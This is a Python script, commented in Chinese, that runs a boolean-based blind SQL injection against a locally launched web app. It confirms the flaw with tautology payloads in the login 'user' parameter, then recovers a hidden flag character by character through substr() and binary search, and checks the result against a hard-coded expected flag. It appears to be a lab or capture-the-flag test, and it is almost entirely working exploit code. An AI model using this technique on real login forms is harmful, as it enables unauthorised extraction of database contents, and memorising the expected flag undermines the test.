#!/usr/bin/env python3
"""boolean-based blind SQLi：以 substr()+二分搜尋逐字元抽出 secret.flag。
注入點在 user 參數，靠「Welcome/Denied」布林回應判斷真偽。僅對自建本機服務。"""
import urllib.request, urllib.parse, time
import web_app
web_app.serve(8099); time.sleep(0.3)
BASE="http://127.0.0.1:8099/login"
def oracle(payload_user):
    q=urllib.parse.urlencode({"user":payload_user,"pass":"x"})
    return b"Welcome" in urllib.request.urlopen(BASE+"?"+q,timeout=5).read()
# 先確認注入存在：永真
assert oracle("admin' OR '1'='1"), "注入不成立"
assert not oracle("admin' AND '1'='2"), "布林 oracle 失效"
# 逐字元二分搜尋 flag 長度與內容
def inj(cond): return "nobody' OR (%s) -- "%cond
# 長度
L=0
while L<80 and oracle(inj("length((SELECT flag FROM secret))>%d"%L)): L+=1
flag=""
for i in range(1,L+1):
    lo,hi=32,126
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(inj("unicode(substr((SELECT flag FROM secret),%d,1))>%d"%(i,mid))): lo=mid+1
        else: hi=mid
    flag+=chr(lo)
print("[*] 抽出長度 =",L)
print("[*] 盲注還原 flag =",flag)
import sys; sys.exit(0 if flag=="FLAG{bl1nd_b00l34n_sqli_substr_3xtr4ct10n}" else 1)
